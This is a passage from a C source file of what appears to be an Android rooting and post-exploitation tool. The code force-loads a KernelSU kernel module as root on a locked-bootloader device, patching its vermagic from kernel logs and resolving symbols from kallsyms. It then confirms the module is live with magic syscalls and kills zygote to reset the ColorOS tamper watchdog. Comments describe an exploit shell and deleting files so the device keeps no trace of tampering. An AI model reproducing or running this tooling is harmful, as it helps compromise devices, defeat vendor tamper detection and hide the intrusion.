      p[7 - i] = (unsigned char)(v >> (8 * i));
    }
  }
}

/* One outstanding SHN_UNDEF relocation site: patch st_shndx@+6 and
 * st_value@+8 (Elf64_Sym) once its name shows up in kallsyms. */
struct magica_undef {
  size_t off;
  uint32_t st_name;
  int resolved;
};

struct magica_resolve_ctx {
  unsigned char *buf;
  int le;
  size_t sym_off;
  size_t str_off;
  size_t str_size;
  struct magica_undef *undef;
  size_t cnt;
  size_t remaining;
  int resolved;
};

/* for_each_kernel_symbols callback: relocate every site whose name matches
 * (upstream unresolved_symbols.remove), return 0 once all are resolved so
 * the kallsyms walk can stop early. */
static int magica_resolve_cb(void *ctx, const char *name, uint64_t addr) {
  struct magica_resolve_ctx *c = ctx;
  for (size_t i = 0; i < c->cnt; i++) {
    struct magica_undef *u = &c->undef[i];
    if (u->resolved || u->st_name >= c->str_size) {
      continue;
    }
    const char *sym = (const char *)(c->buf + c->str_off + u->st_name);
    if (strcmp(sym, name) != 0) {
      continue;
    }
    /* st_shndx@+6 and st_value@+8, both in the module's endianness
     * (upstream pwrite_with(ctx) writes the whole Elf64_Sym). */
    if (c->le) {
      c->buf[c->sym_off + u->off + 6] = (unsigned char)(SHN_ABS & 0xff);
      c->buf[c->sym_off + u->off + 7] = (unsigned char)((SHN_ABS >> 8) & 0xff);
    } else {
      c->buf[c->sym_off + u->off + 6] = (unsigned char)((SHN_ABS >> 8) & 0xff);
      c->buf[c->sym_off + u->off + 7] = (unsigned char)(SHN_ABS & 0xff);
    }
    magica_elf_write_word(c->buf + c->sym_off + u->off + 8, addr, c->le);
    u->resolved = 1;
    c->resolved++;
    if (--c->remaining == 0) {
      return 0;
    }
  }
  return 1;
}

/*
 * ksuinit vermagic repair: init_module failed (usually ENOEXEC because
 * the ko was built for a different sublevel). The kernel logs
 * "version magic 'X' should be 'Y'" to /dev/kmsg — read Y, then append a
 * replacement .modinfo entry ("vermagic=Y") to the ELF buffer and update
 * the .modinfo section header's sh_offset/sh_size. Retry init_module.
 */

/* ksuinit::open_kmsg_at_end — try /dev/kmsg then /kmsg; open read+NONBLOCK
 * and seek to the END so a later read only returns records written after
 * this point. Returns the fd, or -1. */
static int magica_open_kmsg_at_end(void) {
  const char *paths[] = {"/dev/kmsg", "/kmsg", NULL};
  int fd = -1;
  for (int i = 0; paths[i]; i++) {
    fd = open(paths[i], O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0) {
      continue;
    }
    if (lseek(fd, 0, SEEK_END) == (off_t)-1) {
      pr_warning("magica: cannot seek %s to end errno=%d\n", paths[i], errno);
      fsync(STDERR_FILENO);
      close(fd);
      fd = -1;
      continue;
    }
    pr_info("magica: reading kernel log from %s\n", paths[i]);
    fsync(STDERR_FILENO);
    return fd;
  }
  return -1;
}

/* ksuinit::read_new_kmsg — drain records written since open-at-end, adding
 * a '\n' after each 8192-byte record so extract scans them as lines. Stops
 * on 0 bytes (EOF) or EAGAIN/EWOULDBLOCK (O_NONBLOCK, no more records). */
static int magica_kmsg_read(int fd, char *out, size_t out_len) {
  char buf[8192];
  size_t off = 0;
  if (out_len == 0) {
    return -1;
  }
  for (;;) {
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n == 0) {
      break;
    }
    if (n < 0) {
      if (errno == EAGAIN || errno == EWOULDBLOCK || errno == EINTR) {
        break;
      }
      return -1;
    }
    size_t c = (size_t)n;
    if (c > out_len - 1 - off) {
      /* cap reached: keep the NEWEST bytes. The vermagic record we are
       * hunting was emitted by the init_module that just failed, i.e. it
       * is the most recent log line — dropping it (as a naive tail-fill
       * would) silently defeats the whole repair path. Slide the window:
       * discard the oldest bytes to make room for this chunk. */
      size_t cap = out_len - 1;
      if (c >= cap) {
        memcpy(out, buf + (c - cap), cap);
        off = cap;
      } else {
        size_t drop = off + c - cap;
        memmove(out, out + drop, off - drop);
        off -= drop;
        memcpy(out + off, buf, c);
        off += c;
      }
    } else {
      memcpy(out + off, buf, c);
      off += c;
    }
    if (off < out_len - 1) {
      out[off++] = '\n';
    }
  }
  out[off] = '\0';
  return 0;
}

/* ksuinit::extract_required_vermagic — scan records NEWEST first
 * (lines().rev()), split each on the first ';' (kmsg record header
 * "<pri>,<seq>,<ts>,-;MESSAGE"), then return the first
 * "version magic 'X' should be 'Y'" match's Y. */
static int magica_extract_vermagic(const char *kmsg, char *out,
                                   size_t out_len) {
  const char *prefix = "version magic '";
  const char *sep = "' should be '";
  size_t prefix_len = strlen(prefix);
  size_t sep_len = strlen(sep);
  const char *end = kmsg + strlen(kmsg);
  const char *rec_end = end;

  while (rec_end > kmsg) {
    /* find the start of the record preceding rec_end */
    const char *rec_start = rec_end;
    while (rec_start > kmsg && rec_start[-1] != '\n') {
      rec_start--;
    }
    const char *message = rec_start;
    const char *semi = memchr(message, ';', (size_t)(rec_end - message));
    if (semi) {
      message = semi + 1;
    }
    const char *p = strstr(message, prefix);
    if (p && p < rec_end) {
      const char *a = p + prefix_len;
      const char *s = (a < rec_end) ? strstr(a, sep) : NULL;
      if (s && s + sep_len <= rec_end) {
        const char *b = s + sep_len;
        const char *q = memchr(b, '\'', (size_t)(rec_end - b));
        if (q && q > b && (size_t)(q - b) < out_len) {
          memcpy(out, b, (size_t)(q - b));
          out[q - b] = '\0';
          return 0;
        }
      }
    }
    /* step before the trailing '\n' that fed rec_start */
    if (rec_start == kmsg) {
      break;
    }
    rec_end = rec_start - 1;
  }
  return -1;
}

static int magica_replace_vermagic(unsigned char **bufp, size_t *lenp,
                                   const char *required, int le) {
  unsigned char *buf = *bufp;
  size_t len = *lenp;
  if (len < sizeof(Elf64_Ehdr)) {
    return -1;
  }
  Elf64_Ehdr *eh = (Elf64_Ehdr *)buf;
  size_t shoff = (size_t)eh->e_shoff;
  size_t shentsz = (size_t)eh->e_shentsize;
  size_t shnum = (size_t)eh->e_shnum;
  size_t shstrndx = (size_t)eh->e_shstrndx;
  size_t sectab_len = 0;
  size_t shstr_ent = 0;
  /*
   * AUDIT H (2026-12-05): field accesses below read a full Elf64_Shdr
   * (+0x30 sh_addralign, +0x38 sh_entsize), and the .modinfo header is
   * WRITTEN at +0x18/+0x20. With shentsz < sizeof(Elf64_Shdr) those accesses
   * can run past the end of the (realloc'd) module buffer → heap OOB write.
   * The .ko lives on /data/local/tmp and is a tamper surface, so a shell-uid
   * attacker controls this value.
   */
  if (shentsz < sizeof(Elf64_Shdr)) {
    pr_warning("magica: bad e_shentsize %zu (need >=%zu) for vermagic patch\n",
               shentsz, sizeof(Elf64_Shdr));
    fsync(STDERR_FILENO);
    return -1;
  }
  if (!shoff || !shentsz || shnum == 0 || shstrndx >= shnum ||
      magica_mul_overflow(shentsz, shnum, &sectab_len) ||
      magica_add_overflow(shoff, sectab_len, &sectab_len) ||
      sectab_len > len ||
      magica_mul_overflow(shentsz, shstrndx, &shstr_ent) ||
      magica_add_overflow(shoff, shstr_ent, &shstr_ent) ||
      magica_add_overflow(shstr_ent, 0x40, &shstr_ent) || shstr_ent > len) {
    return -1;
  }

  /* locate section header string table */
  const unsigned char *shstr_sh = buf + shoff + shstrndx * shentsz;
  size_t shstr_off = (size_t)magica_elf_word(shstr_sh + 0x18, le);
  size_t shstr_size = (size_t)magica_elf_word(shstr_sh + 0x20, le);
  size_t shstr_end = 0;
  if (magica_add_overflow(shstr_off, shstr_size, &shstr_end) ||
      shstr_end > len) {
    return -1;
  }

  /* find .modinfo section header */
  size_t modinfo_idx = (size_t)-1;
  size_t modinfo_off = 0, modinfo_size = 0, modinfo_align = 1;
  for (size_t i = 0; i < shnum; i++) {
    const unsigned char *sh = buf + shoff + i * shentsz;
    uint32_t name_off = (uint32_t)magica_elf_word(sh, le);
    if (name_off >= shstr_size) {
      continue;
    }
    const char *name = (const char *)(buf + shstr_off + name_off);
    /* AUDIT R42: verify NUL terminator lies within shstrtab before strcmp. */
    if (!(name_off < shstr_size) ||
        strnlen(name, shstr_size - name_off) >= (shstr_size - name_off)) {
      continue;
    }
    if (strcmp(name, ".modinfo") == 0) {
      modinfo_idx = i;
      modinfo_off = (size_t)magica_elf_word(sh + 0x18, le);
      modinfo_size = (size_t)magica_elf_word(sh + 0x20, le);
      modinfo_align = (size_t)magica_elf_word(sh + 0x30, le);
      if (modinfo_align < 1) {
        modinfo_align = 1;
      }
      break;
    }
  }
  size_t modinfo_end = 0;
  if (modinfo_idx == (size_t)-1 ||
      magica_add_overflow(modinfo_off, modinfo_size, &modinfo_end) ||
      modinfo_end > len) {
    return -1;
  }

  /* build replacement modinfo: copy old entries, replace vermagic= */
  char replacement[512];
  snprintf(replacement, sizeof(replacement), "vermagic=%s", required);
  size_t new_len = 0;
  size_t old_scan = modinfo_off;
  size_t old_end = modinfo_off + modinfo_size;
  /* dry-run size + presence check. AUDIT FIX: if the old .modinfo has NO
   * vermagic= entry, the replacement must be APPENDED — the old code
   * computed new_len without it and the write loop then overflowed the
   * buffer by repl_len+1 bytes. */
  size_t repl_len = strlen(replacement);
  int replaced = 0;
  while (old_scan < old_end) {
    size_t entry_len = strnlen((char *)buf + old_scan, old_end - old_scan);
    if (entry_len > 0) {
      if (strncmp((char *)buf + old_scan, "vermagic=", 9) == 0) {
        /* replace the FIRST vermagic= entry; drop any later duplicates
         * (ksuinit: `if !replaced { .. replaced = true }` else skip). */
        if (!replaced) {
          new_len += repl_len + 1;
          replaced = 1;
        }
      } else {
        new_len += entry_len + 1;
      }
    }
    old_scan += entry_len + 1;
  }
  if (!replaced) {
    new_len += repl_len + 1;
  }
  if (new_len == 0) {
    new_len = repl_len + 1;
  }

  /* align_up(buffer.len(), sh_addralign) — ksuinit::align_up: clamp to >=1,
   * require a power of two, round up (append at an aligned offset). */
  size_t align = modinfo_align < 1 ? 1 : modinfo_align;
  if ((align & (align - 1)) != 0) {
    pr_warning("magica: invalid .modinfo alignment %zu\n", align);
    fsync(STDERR_FILENO);
    return -1;
  }
  size_t append_off = 0;
  if (magica_add_overflow(len, align - 1, &append_off)) {
    pr_warning("magica: .modinfo align overflow\n");
    fsync(STDERR_FILENO);
    return -1;
  }
  append_off &= ~(align - 1);

  /* grow buffer */
  size_t new_total = 0;
  if (magica_add_overflow(append_off, new_len, &new_total)) {
    return -1;
  }
  unsigned char *nbuf = realloc(buf, new_total);
  if (!nbuf) {
    return -1;
  }
  buf = nbuf;
  memset(buf + len, 0, append_off - len);

  /* write new modinfo content */
  size_t wp = append_off;
  old_scan = modinfo_off;
  replaced = 0;
  while (old_scan < old_end) {
    size_t entry_len = strnlen((char *)buf + old_scan, old_end - old_scan);
    if (entry_len > 0) {
      if (strncmp((char *)buf + old_scan, "vermagic=", 9) == 0) {
        if (!replaced) {
          memcpy(buf + wp, replacement, repl_len);
          wp += repl_len;
          buf[wp++] = '\0';
          replaced = 1;
        }
      } else {
        memcpy(buf + wp, buf + old_scan, entry_len);
        wp += entry_len;
        buf[wp++] = '\0';
      }
    }
    old_scan += entry_len + 1;
  }
  if (!replaced) {
    /* .modinfo had no vermagic= entry — append the replacement */
    memcpy(buf + wp, replacement, repl_len);
    wp += repl_len;
    buf[wp++] = '\0';
  }

  /* update .modinfo section header: sh_offset@+0x18, sh_size@+0x20 */
  unsigned char *modinfo_sh = buf + shoff + modinfo_idx * shentsz;
  magica_elf_write_word(modinfo_sh + 0x18, append_off, le);
  magica_elf_write_word(modinfo_sh + 0x20, new_len, le);

  *bufp = buf;
  *lenp = new_total;
  return 0;
}

/*
 * AUDIT C-5 (2026-12-05): confirm the KernelSU module is really live after
 * init_module() reported success. /proc/modules is the authoritative signal
 * (ColorOS masks kallsyms addresses but not module names) and it is exactly
 * the check handoff §11.8 says to trust instead of the 【7/7】 banner.
 *
 * Returns 1 only when the module shows up; logs loudly when it does not.
 */
static int magica_ksu_probe_loaded(void);

static int magica_ksu_confirm(const char *path) {
  /*
   * AUDIT H-2 (round 2, 2026-12-05): poll the whole of /proc/modules (not a
   * single truncated 8 KiB read) and prefer the authoritative KSU probe when
   * it is available — "name present in /proc/modules" is weaker than "the KSU
   * driver answers prctl/reboot magic", and the driver probe is what actually
   * proves the module is live.
   *
   * Window: 20 x 50 ms = 1 s was too tight for init_module -> list-visible on a
   * loaded device; use 60 x 100 ms = 6 s.
   */
  for (int i = 0; i < 60; i++) {
    if (magica_ksu_probe_loaded()) {
      pr_info("magica: KSU confirmed live via driver probe (%s)\n", path);
      fsync(STDERR_FILENO);
      return 1;
    }
    if (proc_modules_has("kernelsu")) {
      pr_info("magica: KSU confirmed live in /proc/modules (%s)\n", path);
      fsync(STDERR_FILENO);
      return 1;
    }
    usleep(100000);
  }
  pr_warning("magica: init_module reported success but neither /proc/modules "
             "nor the KSU driver probe sees kernelsu — module did NOT take "
             "effect (%s)\n", path);
  fsync(STDERR_FILENO);
  return 0;
}

/* ksuinit::load_module: relocate UNDEF syms from kallsyms then
 * init_module(); on failure read the required vermagic from /dev/kmsg,
 * rewrite .modinfo and retry. */
int magica_load_module(const char *path, const char *params) {
  unsigned char *buf = NULL;
  size_t len = 0;
  if (magica_read_file(path, &buf, &len) != 0) {
    pr_warning("magica: cannot read module %s\n", path);
    return 0;
  }

  if (len < sizeof(Elf64_Ehdr)) {
    free(buf);
    return 0;
  }
  Elf64_Ehdr *eh = (Elf64_Ehdr *)buf;
  if (memcmp(eh->e_ident, ELFMAG, SELFMAG) != 0 || eh->e_ident[EI_CLASS] != ELFCLASS64) {
    pr_warning("magica: not an ELF64 module: %s\n", path);
    free(buf);
    return 0;
  }
  int le = eh->e_ident[EI_DATA] == ELFDATA2LSB;
  size_t shoff = (size_t)eh->e_shoff;
  size_t shentsz = (size_t)eh->e_shentsize;
  size_t shnum = (size_t)eh->e_shnum;
  size_t shstrndx = (size_t)eh->e_shstrndx;

  /* locate .symtab and its string table */
  size_t sym_off = 0, sym_size = 0, sym_entsize = 0;
  size_t str_off = 0, str_size = 0;
  size_t sectab_len = 0;
  /*
   * AUDIT H (2026-12-05): shentsz was only checked != 0, but every accessor
   * reads a full Elf64_Shdr (0x40 bytes). With shentsz < 0x40 the LAST entry
   * runs past the end of the section table — and if the table ends exactly at
   * EOF, past the end of the buffer (OOB read, and OOB write when the
   * .modinfo header is patched). Require a sane entry size.
   */
  if (shentsz < sizeof(Elf64_Shdr)) {
    pr_warning("magica: bad e_shentsize %zu (need >=%zu) in %s\n", shentsz,
               sizeof(Elf64_Shdr), path);
    fsync(STDERR_FILENO);
    free(buf);
    return 0;
  }
  /*
   * AUDIT H-9 (round 2, 2026-12-05): this used to be a bare `if (...) { parse }`
   * — when the section table did not validate (overflow, out of range, shnum 0)
   * the whole block was silently skipped, sym_off stayed 0, the caller only
   * logged "no .symtab", and init_module was still called with an unrelocated
   * buffer. A malformed .ko must be rejected, not half-parsed.
   */
  if (shnum == 0 || shentsz == 0 ||
      magica_mul_overflow(shentsz, shnum, &sectab_len) ||
      magica_add_overflow(shoff, sectab_len, &sectab_len) ||
      sectab_len > len) {
    pr_warning("magica: unusable section table in %s (shnum=%zu shentsz=%zu "
               "shoff=%zx len=%zu)\n", path, (size_t)shnum, shentsz, (size_t)shoff,
               len);
    fsync(STDERR_FILENO);
    free(buf);
    return 0;
  }
  {
    /* first find section header string table */
    size_t shstr_off = 0, shstr_size = 0, shstr_end = 0;
    int shstr_ok = 0;
    if (shstrndx < shnum) {
      const unsigned char *sh =
          buf + shoff + shstrndx * shentsz;
      shstr_off = (size_t)magica_elf_word(sh + 0x18, le);
      shstr_size = (size_t)magica_elf_word(sh + 0x20, le);
      /*
       * AUDIT C-6 (round 2, 2026-12-05): .symtab/.strtab/.modinfo all got
       * their offset+size validated against `len`, but the section-header
       * STRING table did not. shstr_off is read straight out of the file, so
       * `buf + shstr_off + name_off` below could point anywhere and strcmp()
       * would walk off the allocation (the .ko lives in shell-writable
       * /data/local/tmp and is parsed as root).
       */
      if (magica_add_overflow(shstr_off, shstr_size, &shstr_end) ||
          shstr_end > len) {
        pr_warning("magica: shstrtab out of range (off=%zx size=%zx len=%zu) "
                   "in %s\n", shstr_off, shstr_size, len, path);
        fsync(STDERR_FILENO);
        free(buf);
        return 0;
      }
      shstr_ok = 1;
    }
    for (size_t i = 0; i < shnum; i++) {
      const unsigned char *sh = buf + shoff + i * shentsz;
      uint32_t name_off = (uint32_t)magica_elf_word(sh, le);
      size_t sh_off = (size_t)magica_elf_word(sh + 0x18, le);
      size_t sh_sz = (size_t)magica_elf_word(sh + 0x20, le);
      size_t sh_es = (size_t)magica_elf_word(sh + 0x38, le);
      if (!shstr_ok || name_off >= shstr_size) {
        continue;
      }
      const char *name = (const char *)(buf + shstr_off + name_off);
      /*
       * AUDIT H-1 (round 2): the name is not guaranteed to be NUL-terminated
       * inside the shstrtab; bound the comparison by the table end so a
       * malformed .ko cannot make us read past the buffer.
       */
      size_t name_max = shstr_end - (shstr_off + name_off);
      if (strnlen(name, name_max) >= name_max) {
        continue; /* unterminated — not a usable section name */
      }
      if (strcmp(name, ".symtab") == 0) {
        sym_off = sh_off;
        sym_size = sh_sz;
        sym_entsize = sh_es ? sh_es : sizeof(Elf64_Sym);
      } else if (strcmp(name, ".strtab") == 0) {
        str_off = sh_off;
        str_size = sh_sz;
      } else if (strcmp(name, ".modinfo") == 0) {
        /* saved for vermagic patch; offsets captured later if needed */
      }
    }
  }

  if (!sym_off || sym_size < sizeof(Elf64_Sym)) {
    pr_warning("magica: no .symtab in %s (size=%zu)\n", path, sym_size);
    sym_off = 0;
  }
  /* reject a .symtab/.strtab that reaches past the mapped buffer
   *
   * AUDIT H (2026-12-05): the old test was `(str_off && (...))`, so a .strtab
   * whose sh_offset was 0 (malformed/tampered) skipped the bound check
   * entirely while str_size stayed attacker-controlled. st_name was then only
   * compared against str_size, so buf + str_off + st_name could be far out of
   * range and strcmp() in the resolve callback walked off the allocation.
   * Treat "offset==0 with a non-zero size" as invalid too. */
  {
    size_t sym_end = 0, str_end = 0;
    int sym_bad =
        (sym_off || sym_size) &&
        (magica_add_overflow(sym_off, sym_size, &sym_end) || sym_end > len);
    int str_bad =
        (str_off || str_size) &&
        (magica_add_overflow(str_off, str_size, &str_end) || str_end > len);
    if (sym_bad || str_bad) {
      pr_warning("magica: .symtab/.strtab out of range in %s\n", path);
      fsync(STDERR_FILENO);
      free(buf);
      return 0;
    }
    if (str_off == 0) {
      /* No usable string table: no symbol name can be resolved. */
      str_size = 0;
    }
    /*
     * AUDIT H-1 (round 2, 2026-12-05): the range check above only proves the
     * table lies inside the buffer, not that each name inside it is
     * NUL-terminated. Treat "last byte is not NUL" as a malformed table so
     * strcmp() in magica_resolve_cb cannot run past str_end into (or past) the
     * allocation when str_end == len.
     */
    if (str_off && str_size && buf[str_end - 1] != '\0') {
      pr_warning("magica: .strtab is not NUL-terminated in %s "
                 "(off=%zx size=%zx)\n", path, str_off, str_size);
      fsync(STDERR_FILENO);
      free(buf);
      return 0;
    }
  }

  /* Collect every SHN_UNDEF symbol (name still reachable in .strtab), then
   * stream /proc/kallsyms once and relocate each match — ksuinit
   * load_module's unresolved_symbols + for_each_kernel_symbols. The kptr
   * guard is scoped to the walk (dropped on every path inside it). */
  size_t nsyms = (sym_off && sym_entsize) ? sym_size / sym_entsize : 0;
  struct magica_undef *undef =
      nsyms > 0 ? calloc(nsyms, sizeof(*undef)) : NULL;
  size_t undef_cnt = 0;
  if (undef) {
    for (size_t i = 1; i < nsyms; i++) {
      size_t off = i * sym_entsize;
      if (off + sizeof(Elf64_Sym) > sym_size) {
        break;
      }
      const unsigned char *s = buf + sym_off + off;
      uint32_t st_name = (uint32_t)magica_elf_word(s, le);
      uint16_t st_shndx = (uint16_t)magica_elf_word(s + 6, le);
      if (st_shndx != SHN_UNDEF || st_name == 0 || st_name >= str_size) {
        continue;
      }
      undef[undef_cnt].off = off;
      undef[undef_cnt].st_name = st_name;
      undef[undef_cnt].resolved = 0;
      undef_cnt++;
    }
  }

  struct magica_resolve_ctx rctx = {
      .buf = buf,
      .le = le,
      .sym_off = sym_off,
      .str_off = str_off,
      .str_size = str_size,
      .undef = undef,
      .cnt = undef_cnt,
      .remaining = undef_cnt,
      .resolved = 0,
  };
  if (undef_cnt > 0) {
    pr_info("magica: resolving %zu undefined symbols via kallsyms...\n",
            undef_cnt);
    fsync(STDERR_FILENO);
    if (magica_for_each_kernel_symbols(magica_resolve_cb, &rctx) != 0) {
      pr_warning("magica: kallsyms walk failed; continuing with what resolved\n");
      fsync(STDERR_FILENO);
    }
  }
  for (size_t i = 0; undef && i < undef_cnt; i++) {
    if (!undef[i].resolved) {
      pr_warning("magica: cannot find symbol: %s\n",
                 (const char *)(buf + str_off + undef[i].st_name));
    }
  }
  int resolved = rctx.resolved;
  int unresolved = (int)(undef_cnt - (size_t)rctx.resolved);
  fsync(STDERR_FILENO);
  free(undef);
  pr_info("magica: relocated %d/%d undefined symbols\n", resolved,
          resolved + unresolved);
  fsync(STDERR_FILENO);

  /* Open /dev/kmsg at its END before loading so the post-failure read only
   * returns records this init_module writes (ksuinit::load_module). */
  int kmsg_fd = magica_open_kmsg_at_end();
  if (kmsg_fd < 0) {
    pr_warning("magica: cannot prepare kmsg fallback errno=%d\n", errno);
    fsync(STDERR_FILENO);
  }

  /* init_module */
  int ret = syscall(SYS_init_module, buf, len, params ? params : "");
  if (ret == 0) {
    if (kmsg_fd >= 0) {
      close(kmsg_fd);
    }
    pr_info("magica: init_module ok %s\n", path);
    fsync(STDERR_FILENO);
    free(buf);
    /*
     * AUDIT C-5 (2026-12-05): init_module()==0 only means "some module was
     * accepted". Confirm the KernelSU module is actually live before
     * reporting success — handoff §11.8 documents a run where the load was
     * skipped while the exploit still printed success.
     *
     * AUDIT L-5 (round 2): confirm BEFORE unlinking. The old order deleted the
     * .ko first, so a failed confirmation left the operator with no module file
     * to retry from.
     */
    int ok = magica_ksu_confirm(path);
    if (ok) {
      magica_unlink_module(path);
    } else {
      pr_warning("magica: keeping %s for a retry (confirmation failed)\n",
                 path);
      fsync(STDERR_FILENO);
    }
    return ok;
  }
  int saved_errno = errno;

  /* vermagic repair: read the NEW kmsg records, reverse-scan for the
   * required magic; if none, report the failure and its logs verbatim. */
  char kmsg[65536];
  kmsg[0] = '\0';
  if (kmsg_fd >= 0) {
    if (magica_kmsg_read(kmsg_fd, kmsg, sizeof(kmsg)) != 0) {
      kmsg[0] = '\0';
    }
    close(kmsg_fd);
  }
  char required[256];
  if (magica_extract_vermagic(kmsg, required, sizeof(required)) != 0) {
    pr_warning("magica: init_module failed errno=%d (%s); no vermagic "
               "mismatch; kernel log:\n%s\n",
               saved_errno, strerror(saved_errno), kmsg);
    fsync(STDERR_FILENO);
    free(buf);
    /*
     * AUDIT H-7 (round 2): every failure path used to leave the .ko on disk at
     * a /data path, i.e. surviving reboot. That is a tamper artifact for a
     * locked-bootloader device that is supposed to leave no trace. Keep it only
     * when the operator explicitly asked (GHOSTLOCK_KEEP_MODULE=1, honoured
     * inside magica_unlink_module).
     */
    magica_unlink_module(path);
    return 0;
  }
  pr_warning("magica: kernel requires vermagic '%s'; replacing and retrying\n",
             required);
  fsync(STDERR_FILENO);
  if (magica_replace_vermagic(&buf, &len, required, le) != 0) {
    pr_warning("magica: vermagic replacement failed\n");
    fsync(STDERR_FILENO);
    free(buf);
    magica_unlink_module(path); /* AUDIT H-7 */
    return 0;
  }
  /* retry init_module ONCE */
  ret = syscall(SYS_init_module, buf, len, params ? params : "");
  if (ret == 0) {
    pr_info("magica: init_module ok after vermagic repair %s\n", path);
    fsync(STDERR_FILENO);
    free(buf);
    int ok = magica_ksu_confirm(path); /* AUDIT L-5: confirm before unlink */
    if (ok) {
      magica_unlink_module(path);
    }
    return ok;
  }
  pr_warning("magica: init_module still failed errno=%d (%s)\n", errno,
             strerror(errno));
  fsync(STDERR_FILENO);
  free(buf);
  magica_unlink_module(path); /* AUDIT H-7 */
  return 0;
}

/* Android soft reboot: kill zygote ONLY (a.so restart_zygote_direct).
 * init respawns zygote → zygote respawns system_server; the old
 * system_server exits by itself (watchdog sees the dead zygote) and
 * persists its state cleanly. DO NOT kill system_server directly — a
 * SIGKILL'd system_server leaves packages.xml / permission caches
 * half-written, and every newly started app then crashes (observed:
 * all apps except already-running ones crash after our soft reboot).
 * The ColorOS tamper watchdog (under system_server/app zygote) dies with
 * the framework tree either way, resetting its 15s reboot timer.
 *
 * adbd, the exploit shell and the su daemon are NOT under zygote — they
 * survive, so the adb session and su stay usable.
 */
static int magica_kill_comm(const char *want) {
  int killed = 0;
  DIR *pd = opendir("/proc");
  if (!pd) {
    return 0;
  }
  struct dirent *pde;
  while ((pde = readdir(pd)) != NULL) {
    char *end = NULL;
    long pl = strtol(pde->d_name, &end, 10);
    if (pl <= 1 || end == NULL || *end != '\0') {
      continue;
    }
    char cp[64];
    /* a.so parity: match argv[0] basename from /proc/PID/cmdline —
     * zygote rewrites argv[0] to "zygote64". The old comm-based match
     * NEVER fired because fgets keeps the trailing '\n'
     * (strcmp("zygote64\n","zygote64") != 0) — run115 proved it: the
     * log said "soft reboot" but zygote STIME never changed, so the
     * ColorOS watchdog was never reset (run114 rebooted ~20min later). */
    snprintf(cp, sizeof(cp), "/proc/%ld/cmdline", pl);
    int cf = open(cp, O_RDONLY | O_CLOEXEC);
    char cmd[128];
    memset(cmd, 0, sizeof(cmd));
    ssize_t got = -1;
    if (cf >= 0) {
      got = read(cf, cmd, sizeof(cmd) - 1);
      close(cf);
    }
    const char *base = cmd;
    if (got > 0) {
      char *slash = strrchr(cmd, '/');
      if (slash) {
        base = slash + 1;
      }
    } else {
      /* fallback: comm with trailing whitespace stripped */
      snprintf(cp, sizeof(cp), "/proc/%ld/comm", pl);
      cf = open(cp, O_RDONLY | O_CLOEXEC);
      if (cf >= 0) {
        got = read(cf, cmd, sizeof(cmd) - 1);
        close(cf);
        if (got > 0) {
          while (got > 0 && (cmd[got - 1] == '\n' || cmd[got - 1] == '\r')) {
            cmd[--got] = '\0';
          }
        }
      }
      base = cmd;
    }
    if (got > 0 && strcmp(base, want) == 0) {
      if (kill((pid_t)pl, SIGKILL) == 0) {
        killed++;
      }
    }
  }
  closedir(pd);
  return killed;
}

int magica_soft_reboot(void) {
  pr_info("magica: soft reboot via zygote kill — reset ColorOS tamper "
          "watchdog\n");
  fsync(STDERR_FILENO);

  /* only zygote (a.so kills cmdline-matched zygote/zygote64; same set
   * here). system_server must exit on its own so its state persists —
   * killing it corrupts framework state and newly launched apps crash. */
  int killed = magica_kill_comm("zygote");
  killed += magica_kill_comm("zygote64");
  pr_info("magica: soft reboot killed %d zygote process(es)\n", killed);
  fsync(STDERR_FILENO);
  return killed > 0;
}

/* ── a.so parity: install_kernelsu (exec libksud.so "late-load") ───────
 *
 * Ghidra-decompiled from a.so (install_kernelsu @ 0x20a5c,
 * kernelsu_probe_loaded @ 0x20c9c, find_libksud_recursive @ 0x212cc).
 * a.so does NOT call init_module directly. It execs libksud.so in
 * "late-load" mode, which BOTH loads the kernel module AND runs the
 * persistent ksud daemon. The daemon survives the framework restart and
 * is what a.so relies on so the zygote kill does not hard reboot.
 *
 *   execl(path, "ksud", "late-load", "--kmi", kmi, "--package-name", pkg,
 *         "--allow-shell")
 */

/* ksuinit::has_kernelsu_legacy — prctl magic 0xDEADBEEF, CMD_GET_VERSION=2,
 * out param is the version; loaded iff version != 0. */
static int magica_ksu_probe_loaded_legacy(void) {
  uint32_t version = 0;
  const int CMD_GET_VERSION = 2;
  (void)syscall(SYS_prctl, 0xDEADBEEF, CMD_GET_VERSION, &version, 0, 0);
  pr_info("magica: KernelSU version (legacy): %u\n", version);
  return version != 0;
}

/* ksuinit::has_kernelsu_v2 — reboot syscall with magic2 returns a driver
 * fd in *fd; ioctl KSU_IOCTL_GET_INFO (0x80104b02), falling back to the
 * legacy _IOC(_IOC_READ,'K',2,0) (0x80004b02) on failure; version != 0. */
static int magica_ksu_probe_loaded_v2(void) {
  const uint32_t KSU_INSTALL_MAGIC1 = 0xDEADBEEF;
  const uint32_t KSU_INSTALL_MAGIC2 = 0xCAFEBABE;
  const uint32_t KSU_IOCTL_GET_INFO = 0x80104b02;
  const uint32_t KSU_IOCTL_GET_INFO_LEGACY = 0x80004b02;

  struct ksu_get_info_cmd {
    uint32_t version;
    uint32_t flags;
    uint32_t features;
    uint32_t uapi_version;
  } cmd;
  struct ksu_get_info_legacy_cmd {
    uint32_t version;
    uint32_t flags;
    uint32_t features;
  } legacy_cmd;

  int fd = -1;
  (void)syscall(SYS_reboot, KSU_INSTALL_MAGIC1, KSU_INSTALL_MAGIC2,
                (unsigned long)0, &fd);
  uint32_t version = 0;
  if (fd >= 0) {
    memset(&cmd, 0, sizeof(cmd));
    if (ioctl(fd, KSU_IOCTL_GET_INFO, &cmd) == 0) {
      version = cmd.version;
    } else {
      memset(&legacy_cmd, 0, sizeof(legacy_cmd));
      if (ioctl(fd, KSU_IOCTL_GET_INFO_LEGACY, &legacy_cmd) == 0) {
        version = legacy_cmd.version;
      }
    }
    close(fd);
  }
  pr_info("magica: KernelSU version (v2): %u\n", version);
  return version != 0;
}

/* ksuinit::has_kernelsu = has_kernelsu_v2() || has_kernelsu_legacy().
 * Returns 1 if the module is live. */
static int magica_ksu_probe_loaded(void) {
  return magica_ksu_probe_loaded_v2() || magica_ksu_probe_loaded_legacy();
}

/* find_libksud_recursive(): depth-limited recursive search under `dir`
 * for a regular file named "libksud.so" whose full path contains `pkg`.
 * Mirrors a.so's find_libksud_recursive("/data/app", pkg, 8, out). */
static int magica_find_libksud_recursive(const char *dir, const char *pkg,
                                         int depth, char *out) {
  if (depth <= 0) {
    return 0;
  }
  DIR *d = opendir(dir);
  if (!d) {
    return 0;
  }
  struct dirent *de;
  while ((de = readdir(d)) != NULL) {
